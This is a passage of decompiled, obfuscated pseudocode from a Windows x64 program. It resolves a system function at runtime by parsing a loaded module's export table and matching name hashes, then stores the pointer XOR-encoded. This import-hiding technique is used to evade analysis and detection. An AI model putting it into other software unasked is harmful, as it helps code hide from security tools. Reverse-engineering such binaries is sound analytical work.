      v346 = (__int128 *)v519;
    v347 = (char *)v346 + 2 * v509;
    LOWORD(v344) = 46;
    v348 = sub_7FF61F579240(v346, v347, v344);
    v349 = v348 != (_QWORD)v347;
    v350 = v348 - (_QWORD)v346;
    if ( v350 != -2 && v349 )
    {
      sub_7FF61F24E070(&v505, &v519, 0i64, v350 >> 1);
      if ( *((_QWORD *)&v520 + 1) >= 8ui64 )
      {
        v375 = v519;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v520 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v519 - 8 - *(_QWORD *)(v519 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v375 = *(_QWORD *)(v519 - 8);
        }
        sub_7FF61F55F4AC(v375);
      }
    }
    else
    {
LABEL_411:
      v506 = v520;
      v505 = v519;
    }
    v483 = v505;
    v484 = v506;
    *(_QWORD *)&v506 = 0i64;
    *((_QWORD *)&v506 + 1) = 7i64;
    LOWORD(v505) = 0;
    v485 = 1;
    sub_7FF61F24DE70(&v556, &v483);
    if ( v485 == 1 )
    {
      if ( *((_QWORD *)&v484 + 1) >= 8ui64 )
      {
        v351 = v483;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v484 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v483 - 8 - *(_QWORD *)(v483 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v351 = *(_QWORD *)(v483 - 8);
        }
        sub_7FF61F55F4AC(v351);
      }
      *(_QWORD *)&v484 = 0i64;
      *((_QWORD *)&v484 + 1) = 7i64;
      LOWORD(v483) = 0;
    }
    v352 = WORD4(v506);
    if ( *((_QWORD *)&v506 + 1) >= 8ui64 )
    {
      v353 = v505;
      if ( (unsigned __int64)(2i64 * *((_QWORD *)&v506 + 1) + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)(v505 - 8 - *(_QWORD *)(v505 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v353 = *(_QWORD *)(v505 - 8);
      }
      v352 = sub_7FF61F55F4AC(v353);
    }
    v520 = v557;
    _AX = v352 - 1;
    v519 = v556;
    HIBYTE(_AX) |= 0x9Au;
    __asm { rcr     ax, 3Eh }
    v355 = *((_QWORD *)&v557 + 1);
    _RCX = v556;
    *(_QWORD *)&_RDI = &v519;
    if ( *((_QWORD *)&v557 + 1) >= 8ui64 )
      *(_QWORD *)&_RDI = v519;
    if ( (_QWORD)v557 )
    {
      *((_QWORD *)&_RDI + 1) = 2 * v557;
      v357 = 0i64;
      do
      {
        *(_WORD *)(_RDI + v357) = sub_7FF61F842EE4(*(unsigned __int16 *)(_RDI + v357));
        v357 += 2i64;
      }
      while ( *((_QWORD *)&_RDI + 1) != v357 );
      _RCX = v519;
      v355 = *((_QWORD *)&v520 + 1);
      v306 = _R15;
      if ( (_QWORD)v520 )
      {
        v299 = &v519;
        if ( *((_QWORD *)&v520 + 1) >= 8ui64 )
          v299 = (__int128 *)v519;
        v358 = -1;
        v359 = 0i64;
        LOWORD(_RDI) = v568;
        do
        {
          _R11D = *((unsigned __int16 *)v299 + v359);
          v361 = dword_7FF61F992E40[(unsigned __int8)(_R11D ^ v358)] ^ (v358 >> 8) ^ 0xFEA1C0DE;
          _SI = -71;
          __asm { rcl     sil, cl }
          _R11D >>= 8;
          *((_QWORD *)&_RDI + 1) = _R11D ^ (unsigned __int8)v361;
          __asm { rcl     r11b, cl }
          v364 = dword_7FF61F992E40[*((_QWORD *)&_RDI + 1)] ^ (v361 >> 8);
          v358 = v364 ^ 0xFEA1C0DE;
          ++v359;
        }
        while ( (_QWORD)v520 != v359 );
        if ( v364 == 656884054 )
        {
          v2 = __CFADD__((_WORD)v299, -12628);
          LOWORD(v299) = (_WORD)v299 - 12628;
          LOBYTE(v299) = _R15 + v2 + (_BYTE)v299;
          v365 = (_DWORD)v299 + 1296535936;
          __asm { rcl     sil, cl }
          *((_QWORD *)&_RDI + 1) = (unsigned int)(__int16)dword_7FF61F992E40;
          v492 = v498;
          v491 = v497[2];
          v490 = v497[1];
          v489 = v497[0];
          LOBYTE(v365) = v365 - (((unsigned __int16)v520 >= (unsigned __int16)_R12) + 0x80);
          v365 ^= 0x6897E927u;
          LOWORD(v365) = v365 - 1;
          __asm { rcl     sil, cl }
          LOBYTE(v365) = v365 - 49;
          v563[0] = v567[0];
          ++BYTE8(_RDI);
          LOWORD(v563[1]) = v567[1];
          v366 = *(_OWORD *)v507;
          *((_QWORD *)&v367 + 1) = *((_QWORD *)&_RDI + 1);
          *(_QWORD *)&v367 = (unsigned int)_R15;
          v368 = *(_OWORD *)&v507[16];
          _R8D = -v365 - 534014325;
          __asm { rcl     r8d, cl }
          v2 = _bittestandset16((__int16 *)&_R8D, v371);
          v486 = v366;
          v487 = v368;
          LOWORD(_R8D) = (_R8D - (v2 + 31125)) | (1 << ((v367 >> 2) & 0xF));
          __asm { rcr     r8b, cl }
          v488 = *(_OWORD *)&v507[32];
          LODWORD(v299) = *(_DWORD *)((char *)v479 + 3);
          *(_DWORD *)((char *)&v559 + 3) = *(_DWORD *)((char *)v479 + 3);
          LODWORD(v559) = v479[0];
          DWORD2(_RDI) = 1;
          v517 = v560;
          v516 = v555;
          __asm { rcr     dl, cl }
          _DX = v554;
          v515 = v554;
          __asm { rcr     dx, cl }
          v514 = v301;
          LOWORD(v513) = _RDI;
          v512 = v562;
          if ( v355 <= 7 )
            goto LABEL_451;
        }
        else
        {
          DWORD2(_RDI) = 0;
          if ( *((_QWORD *)&v520 + 1) < 8ui64 )
            goto LABEL_451;
        }
LABEL_447:
        if ( 2 * v355 + 2 >= 0x1000 )
        {
          if ( (unsigned __int64)(_RCX - 8 - *(_QWORD *)(_RCX - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          _RCX = *(_QWORD *)(_RCX - 8);
        }
        sub_7FF61F55F4AC(_RCX);
      }
      else
      {
        DWORD2(_RDI) = 0;
        LOWORD(_RDI) = v568;
        if ( *((_QWORD *)&v520 + 1) > 7ui64 )
          goto LABEL_447;
      }
    }
    else
    {
      DWORD2(_RDI) = 0;
      __asm { rcr     edi, cl }
      LOWORD(_RDI) = v568;
      v306 = _R15;
      if ( *((_QWORD *)&v557 + 1) > 7ui64 )
        goto LABEL_447;
    }
LABEL_451:
    v322 = *((_QWORD *)&v526 + 1);
    if ( *((_QWORD *)&v526 + 1) < 8ui64 )
      goto LABEL_456;
LABEL_452:
    v376 = v525;
    if ( (unsigned __int64)(2 * v322 + 2) >= 0x1000 )
    {
      if ( (unsigned __int64)(v525 - 8 - *(_QWORD *)(v525 - 8)) >= 0x20 )
        goto LABEL_555;
      v376 = *(_QWORD *)(v525 - 8);
    }
    sub_7FF61F55F4AC(v376);
LABEL_456:
    if ( !DWORD2(_RDI) )
    {
      _R15 = v570;
      if ( (v306 & 1) != 0 )
      {
        v301 = v560;
        v554 = *(_QWORD *)(v560 - 16);
        v555 = *(_QWORD *)(v560 - 8);
        v302 = *(_QWORD *)v560;
        v498 = *(_OWORD *)(v560 + 56);
        v497[2] = *(_OWORD *)(v560 + 40);
        v497[1] = *(_OWORD *)(v560 + 24);
        v497[0] = *(_OWORD *)(v560 + 8);
        LODWORD(_RDI) = *(unsigned __int16 *)(v560 + 72);
        LOWORD(v567[1]) = *(_WORD *)(v560 + 78);
        v567[0] = *(_DWORD *)(v560 + 74);
        v562 = *(_QWORD *)(v560 + 80);
        *(_OWORD *)&v507[16] = *(_OWORD *)(v560 + 104);
        *(_OWORD *)&v507[32] = *(_OWORD *)(v560 + 120);
        *(_OWORD *)v507 = *(_OWORD *)(v560 + 88);
        continue;
      }
      goto LABEL_350;
    }
    break;
  }
  v380 = 0;
LABEL_465:
  if ( v478 )
    sub_7FF61F39F1C7(0i64);
  if ( v380 )
  {
    v440 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v440 + 8) = 32;
    *(_DWORD *)(v440 + 16) = 1780122670;
    *(_WORD *)(v440 + 20) = 280;
    *(_QWORD *)v440 = &unk_7FF61F98AEE0;
    v507[8] = 32;
    *(_QWORD *)v507 = &unk_7FF61F98AEF0;
    v507[16] = 0;
    *(_QWORD *)&v507[24] = v440;
    sub_7FF61F24DD60(&v460, v507);
    v441 = v462;
    v462 = 0i64;
    v442 = v461;
    v461 = 0i64;
    *(_QWORD *)&v497[0] = &unk_7FF61F98AF00;
    *(_OWORD *)((char *)v497 + 8) = 0i64;
    *(_OWORD *)((char *)&v497[1] + 8) = 0i64;
    sub_7FF61F289F10(v497);
    sub_7FF61F21FAE0(&v460);
    *(_QWORD *)v507 = &unk_7FF61F98AEF0;
    if ( *(_QWORD *)&v507[24] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v507[24])(*(_QWORD *)&v507[24], 1i64);
    v541 = 0;
    *(_OWORD *)&v527[8] = v442;
    *(_OWORD *)&v527[24] = v441;
    *(_QWORD *)v527 = &unk_7FF61F98AF00;
    v443 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v443 + 8) = 1;
    *(_DWORD *)(v443 + 16) = 1273154644;
    *(_WORD *)(v443 + 20) = 21;
    *(_QWORD *)v443 = &unk_7FF61F98AA70;
    *(_QWORD *)&v497[0] = v443;
    sub_7FF61F28A0E0(&v527[8], v497);
    if ( *(_QWORD *)&v497[0] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v497[0])(*(_QWORD *)&v497[0], 1i64);
    v444 = *(_QWORD *)&v527[24];
    v445 = *(_QWORD **)&v527[8];
    v446 = *(_QWORD **)&v527[16];
    memset(&v527[8], 0, 32);
    *(_QWORD *)&v497[0] = &unk_7FF61F98AF00;
    *(_OWORD *)((char *)v497 + 8) = 0i64;
    *(_OWORD *)((char *)&v497[1] + 8) = 0i64;
    sub_7FF61F289F10(v497);
    if ( (v541 & 1) == 0 )
    {
      *(_QWORD *)v527 = &unk_7FF61F98AA68;
      v448 = *(void (__fastcall *****)(_QWORD, __int64))&v527[8];
      if ( *(_QWORD *)&v527[8] )
      {
        v449 = *(void (__fastcall *****)(_QWORD, __int64))&v527[16];
        if ( *(_QWORD *)&v527[8] != *(_QWORD *)&v527[16] )
        {
          do
          {
            _RCX = *v448;
            if ( *v448 )
              (**_RCX)(_RCX, 1i64);
            ++v448;
          }
          while ( v448 != v449 );
          v448 = *(void (__fastcall *****)(_QWORD, __int64))&v527[8];
          __asm { rcr     dl, cl }
        }
        if ( *(_QWORD *)&v527[24] - (_QWORD)v448 >= 0x1000ui64 )
        {
          if ( (unsigned __int64)((char *)(v448 - 1) - (char *)*(v448 - 1)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v448 = (void (__fastcall ****)(_QWORD, __int64))*(v448 - 1);
        }
        sub_7FF61F55F4AC(v448);
        if ( v445 == v446 )
        {
LABEL_583:
          if ( (unsigned __int64)(v444 - (_QWORD)v445) >= 0x1000 )
          {
            if ( (unsigned __int64)v445 - *(v445 - 1) - 8 >= 0x20 )
              sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
            v445 = (_QWORD *)*(v445 - 1);
          }
          sub_7FF61F55F4AC(v445);
          __debugbreak();
        }
LABEL_600:
        v453 = v445;
        do
        {
          if ( *v453 )
            (**(void (__fastcall ***)(_QWORD, __int64))*v453)(*v453, 1i64);
          ++v453;
        }
        while ( v453 != v446 );
        goto LABEL_583;
      }
    }
LABEL_582:
    if ( v445 == v446 )
      goto LABEL_583;
    goto LABEL_600;
  }
  v541 = 1;
  *(_QWORD *)v527 = v455;
  *(_QWORD *)&v527[8] = v514;
  *(_QWORD *)&v527[16] = v515;
  *(_QWORD *)&v527[24] = v516;
  *(_QWORD *)&v527[32] = v517;
  v528 = v489;
  v529 = v490;
  v530 = v491;
  v531 = v492;
  v532 = v513;
  v533 = v563[0];
  v534 = v563[1];
  v535 = v512;
  v536 = v486;
  v537 = v487;
  v538 = v488;
  v539 = v306;
  *(_DWORD *)v540 = v559;
  *(_DWORD *)&v540[3] = *(_DWORD *)((char *)&v559 + 3);
  sub_7FF61F871010(v456, v527, 176i64);
  if ( v458 != 1
    || (*((_QWORD *)&_RDI + 1) = v457[0]) == 0i64
    || *(_WORD *)v457[0] != 23117
    || (v381 = *(int *)(v457[0] + 60i64), *(_DWORD *)(v457[0] + v381) != 17744)
    || (v382 = v457[0] + v381, v383 = *(unsigned __int16 *)(v382 + 24), v383 != 267) && v383 != 523 )
  {
    v386 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v386 + 8) = 1;
    *(_DWORD *)(v386 + 16) = 1780122670;
    *(_WORD *)(v386 + 20) = 49;
    *(_QWORD *)v386 = &unk_7FF61F98AA70;
    v507[8] = 32;
    *(_QWORD *)v507 = &unk_7FF61F98AEF0;
    v507[16] = 1;
    *(_QWORD *)&v507[24] = v386;
    sub_7FF61F24DD60(v527, v507);
    v387 = *(_OWORD *)&v527[8];
    LODWORD(_RCX) = v388 | (1 << v388);
    v390 = *(_OWORD *)&v527[24];
    __asm { rcr     rcx, 0AAh }
    memset(&v527[8], 0, 32);
    v461 = v387;
    v462 = v390;
    v460 = (__int64)&unk_7FF61F98AF00;
    LOWORD(_RCX) = _RCX - 12141 + (unsigned __int16)&unk_7FF61F98AF00;
    LOBYTE(v463) = 0;
    _RAX = &unk_7FF61F98AA68;
    __asm { rcr     rcx, 83h }
    *(_QWORD *)v527 = &unk_7FF61F98AA68;
    v392 = *(void (__fastcall ****)(_QWORD, __int64))&v507[24];
    __asm { rcl     ax, 92h }
    *(_QWORD *)v507 = &unk_7FF61F98AEF0;
    if ( !*(_QWORD *)&v507[24] )
      goto LABEL_479;
    goto LABEL_478;
  }
  v384 = 16 * (unsigned int)((unsigned __int16)v383 != 267);
  *(_QWORD *)&_RDI = *(unsigned int *)(v384 + v382 + 120);
  if ( !*(_DWORD *)(v384 + v382 + 120)
    || (_R12 = *(unsigned int *)(v457[0] + _RDI + 24), !*(_DWORD *)(v457[0] + _RDI + 24)) )
  {
LABEL_534:
    v432 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v432 + 8) = 32;
    *(_DWORD *)(v432 + 16) = 1780122670;
    *(_WORD *)(v432 + 20) = 66;
    *(_QWORD *)v432 = &unk_7FF61F98AEE0;
    BYTE8(v519) = 32;
    *(_QWORD *)&v519 = &unk_7FF61F98AEF0;
    LOBYTE(v520) = 0;
    *((_QWORD *)&v520 + 1) = v432;
    sub_7FF61F24DD60(v507, &v519);
    v433 = *(_OWORD *)&v507[8];
    v434 = *(_OWORD *)&v507[24];
    memset(&v507[8], 0, 32);
    *(_QWORD *)v527 = &unk_7FF61F98AF00;
    memset(&v527[8], 0, 32);
    v461 = v433;
    v462 = v434;
    v460 = (__int64)&unk_7FF61F98AF00;
    LOBYTE(v463) = 0;
    sub_7FF61F289F10(v527);
    sub_7FF61F21FAE0(v507);
    *(_QWORD *)&v519 = &unk_7FF61F98AEF0;
    v392 = (void (__fastcall ***)(_QWORD, __int64))*((_QWORD *)&v520 + 1);
    if ( !*((_QWORD *)&v520 + 1) )
      goto LABEL_479;
LABEL_478:
    (**v392)(v392, 1i64);
    goto LABEL_479;
  }
  v568 = v382 + v384 + 120;
  v385 = *(unsigned int *)(v457[0] + _RDI + 32) + v457[0];
  _R15 = 0i64;
  while ( 1 )
  {
    if ( *(_DWORD *)(v385 + 4 * _R15) )
    {
      v416 = (unsigned __int8 *)(*((_QWORD *)&_RDI + 1) + *(unsigned int *)(v385 + 4 * _R15));
      v417 = sub_7FF61F871C40(v416);
      if ( v417 )
      {
        _ECX = -1;
        if ( v417 != 1 )
        {
          __asm { rcl     r8w, cl }
          v421 = v417 & 0xFFFFFFFFFFFFFFFEui64;
          do
          {
            v422 = dword_7FF61F992E40[*v416 ^ (unsigned __int8)_ECX] ^ (_ECX >> 8) ^ 0xFEA1C0DE;
            _R8 = (char)v416;
            __asm { rcl     r8b, 3 }
            _R8D = dword_7FF61F992E40[v416[1] ^ (unsigned __int8)v422] ^ (v422 >> 8);
            _ECX = _R8D ^ 0xFEA1C0DE;
            v416 += 2;
            v421 -= 2i64;
          }
          while ( v421 );
        }
        if ( (v417 & 1) != 0 )
          _R8D = dword_7FF61F992E40[*v416 ^ (unsigned __int8)_ECX] ^ (_ECX >> 8);
        if ( _R8D == -1533381775 )
          break;
      }
    }
    if ( ++_R15 == _R12 )
      goto LABEL_534;
  }
  if ( (unsigned int)_R12 <= (unsigned int)_R15 )
  {
LABEL_540:
    v437 = 0i64;
    goto LABEL_548;
  }
  v436 = *(unsigned int *)(*((_QWORD *)&_RDI + 1)
                         + *(unsigned int *)(*((_QWORD *)&_RDI + 1) + _RDI + 28)
                         + 4i64
                         * *(unsigned __int16 *)(*((_QWORD *)&_RDI + 1)
                                               + *(unsigned int *)(*((_QWORD *)&_RDI + 1) + _RDI + 36)
                                               + 2i64 * (unsigned int)_R15));
  if ( (unsigned int)v436 >= (unsigned int)_RDI )
  {
    if ( (unsigned int)v436 >= (int)_RDI + *(_DWORD *)(v568 + 4) )
      goto LABEL_547;
    *(_QWORD *)v527 = *((_QWORD *)&_RDI + 1);
    *(_QWORD *)&v527[8] = v568;
    v527[16] = 0;
    *(_DWORD *)&v527[20] = _R15;
    sub_7FF61F24E4F0(v456, &v460, v527);
  }
  else
  {
    if ( !(_DWORD)v436 )
      goto LABEL_540;
LABEL_547:
    v437 = v436 + *((_QWORD *)&_RDI + 1);
LABEL_548:
    v460 = v437;
    LOBYTE(v463) = 1;
  }
LABEL_479:
  BYTE8(v497[2]) = v463;
  if ( !(_BYTE)v463 )
  {
    *(_OWORD *)((char *)v497 + 8) = v461;
    *(_OWORD *)((char *)&v497[1] + 8) = v462;
    *(_QWORD *)&v497[0] = &unk_7FF61F98AF00;
    v451 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v451 + 8) = 1;
    *(_DWORD *)(v451 + 16) = 1273154644;
    *(_WORD *)(v451 + 20) = 22;
    *(_QWORD *)v451 = &unk_7FF61F98AA70;
    v460 = v451;
    sub_7FF61F28A0E0((char *)v497 + 8, &v460);
    if ( v460 )
      (**(void (__fastcall ***)(__int64, __int64))v460)(v460, 1i64);
    v444 = *((_QWORD *)&v497[1] + 1);
    *(_OWORD *)((char *)&v497[1] + 8) = 0i64;
    v445 = (_QWORD *)*((_QWORD *)&v497[0] + 1);
    v446 = *(_QWORD **)&v497[1];
    *(_OWORD *)((char *)v497 + 8) = 0i64;
    v460 = (__int64)&unk_7FF61F98AF00;
    v461 = 0i64;
    v462 = 0i64;
    sub_7FF61F289F10(&v460);
    sub_7FF61F24DB10(v497);
    goto LABEL_582;
  }
  v272 = (__int64 (__fastcall *)(__int64, _QWORD, __int128 *, __int64, int *))v460;
  if ( v460 )
    qword_7FF61FA5BB30 = v460 ^ 0x57B13D1AE8C91977i64;
  v257 = v459;
LABEL_483:
  _RCX = &v564;
  BYTE1(_RCX) = __ROL1__((unsigned __int16)&v564 >> 8, 167);
  __asm { rcl     rcx, cl }
  v297 = v272(v257, 0i64, v504, 48i64, &v564);
LABEL_484:
  v395 = v297;
  if ( v297 < 0 )
  {
    v397 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v397 + 8) = 18;
    *(_DWORD *)(v397 + 16) = -1762063649;
    *(_WORD *)(v397 + 20) = 271;
    *(_QWORD *)v397 = &loc_7FF61F98AAB8;
    *(_DWORD *)(v397 + 24) = v395;
    LOBYTE(v461) = -123;
    v460 = (__int64)&unk_7FF61F993860;
    BYTE8(v461) = 5;
    *(_QWORD *)&v462 = v397;
    v398 = sub_7FF61F3E6B90(v497, &v460);
    v257 = *((_QWORD *)&v497[1] + 1);
    _R15 = *(_QWORD *)&v497[2];
    __asm { rcr     rcx, 91h }
    *(_OWORD *)((char *)&v497[1] + 8) = 0i64;
    LOBYTE(_RCX) = _RCX + 5;
    _R12 = *((_QWORD *)&v497[0] + 1);
    v258 = *(_DWORD **)&v497[1];
    LOBYTE(v398) = v398 + 41;
    _RAX = __ROL8__(v398, 34);
    __asm { rcr     rax, 15h }
    *(_OWORD *)((char *)v497 + 8) = 0i64;
    *(_QWORD *)&v497[0] = &unk_7FF61F98AA68;
    __asm { rcr     ch, cl }
    _CL = v462;
    if ( (_QWORD)v462 )
      (**(void (__fastcall ***)(_QWORD, __int64))v462)(v462, 1i64);
    v10 = (unsigned __int64)&unk_7FF61F993858;
    __asm { rcr     dil, cl }
    v11 = 0;
  }
  else
  {
    v396 = LODWORD(v504[2]);
    *(_QWORD *)(v566 + 112) = LODWORD(v504[2]) | 0x100000000i64;
    v10 = v396 | (unsigned __int64)&unk_7FF61F993858 & 0xFFFFFFFF00000000ui64;
    v11 = 1;
  }
  v403 = (volatile signed __int32 *)*((_QWORD *)&v459 + 1);
  if ( *((_QWORD *)&v459 + 1) )
  {
    if ( !_InterlockedDecrement((volatile signed __int32 *)(*((_QWORD *)&v459 + 1) + 8i64)) )
    {
      (**(void (__fastcall ***)(volatile signed __int32 *))v403)(v403);
      if ( !_InterlockedDecrement(v403 + 3) )
        (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v403 + 8i64))(v403);
    }
  }
  v496 = v11;
  if ( v11 )
    goto LABEL_3;
LABEL_494:
  *(_QWORD *)&v494 = _R12;
  *((_QWORD *)&v494 + 1) = v258;
  *(_QWORD *)&v495 = v257;
  v10 = (unsigned __int64)&unk_7FF61F993858;
  v493 = &unk_7FF61F993858;
  *((_QWORD *)&v495 + 1) = _R15;
LABEL_495:
  v404 = v11;
  if ( !v11 )
  {
    v405 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v405 + 8) = 1;
    *(_DWORD *)(v405 + 16) = 1528026707;
    *(_WORD *)(v405 + 20) = 608;
    *(_QWORD *)v405 = &unk_7FF61F98AA70;
    *(_QWORD *)&v497[0] = v405;
    v406 = *((_QWORD *)&v494 + 1);
    v566 = v10;
    if ( *((_QWORD *)&v494 + 1) == (_QWORD)v495 )
    {
      sub_7FF61F225570(&v494, *((_QWORD *)&v494 + 1), v497);
      if ( *(_QWORD *)&v497[0] )
        (***(void (__fastcall ****)(_QWORD, __int64))&v497[0])(*(_QWORD *)&v497[0], 1i64);
    }
    else
    {
      **((_QWORD **)&v494 + 1) = v405;
      *((_QWORD *)&v494 + 1) = v406 + 8;
    }
    *(_QWORD *)&v497[0] = &unk_7FF61F993670;
    v407 = v495;
    __rdtsc();
    v408 = *((_QWORD *)&v495 + 1);
    v495 = 0i64;
    v409 = *((_QWORD *)&v494 + 1);
    v10 = v494;
    v494 = 0i64;
    __rdtsc();
    v497[1] = __PAIR128__(v409, v10);
    *(_QWORD *)&v497[2] = v407;
    *((_QWORD *)&v497[0] + 1) = &unk_7FF61F993858;
    *((_QWORD *)&v497[2] + 1) = v408;
    v410 = (*(__int64 (__fastcall **)(void **, __int64))off_7FF61FA4D0F0)(&off_7FF61FA4D0F0, 48i64);
    *(_QWORD *)v410 = &unk_7FF61F993670;
    *(_OWORD *)(v410 + 16) = __PAIR128__(v409, v10);
    *(_QWORD *)(v410 + 32) = v407;
    *(_QWORD *)(v410 + 8) = &unk_7FF61F993858;
    *(_QWORD *)(v410 + 40) = v408;
    v411 = v481;
    *v481 = &off_7FF61FA4D0F0;
    v411[1] = v410;
    *((_BYTE *)v411 + 16) = 0;
    v404 = v496;
    LODWORD(v10) = v566;
  }
  if ( (v404 & 1) == 0 )
  {
    v493 = &unk_7FF61F98AA68;
    v412 = (_QWORD *)v494;
    if ( (_QWORD)v494 )
    {
      v413 = (_QWORD *)*((_QWORD *)&v494 + 1);
      if ( (_QWORD)v494 != *((_QWORD *)&v494 + 1) )
      {
        do
        {
          if ( *v412 )
            (**(void (__fastcall ***)(_QWORD, __int64))*v412)(*v412, 1i64);
          ++v412;
        }
        while ( v412 != v413 );
        v412 = (_QWORD *)v494;
      }
      if ( (_QWORD)v495 - (_QWORD)v412 >= 0x1000ui64 )
      {
        if ( (unsigned __int64)v412 - *(v412 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v412 = (_QWORD *)*(v412 - 1);
      }
      sub_7FF61F55F4AC(v412);
    }
  }
  if ( v11 )
  {
    v414 = v481;
    *(_DWORD *)v481 = v10;
    *((_BYTE *)v414 + 16) = 1;
  }
  return v481;
}
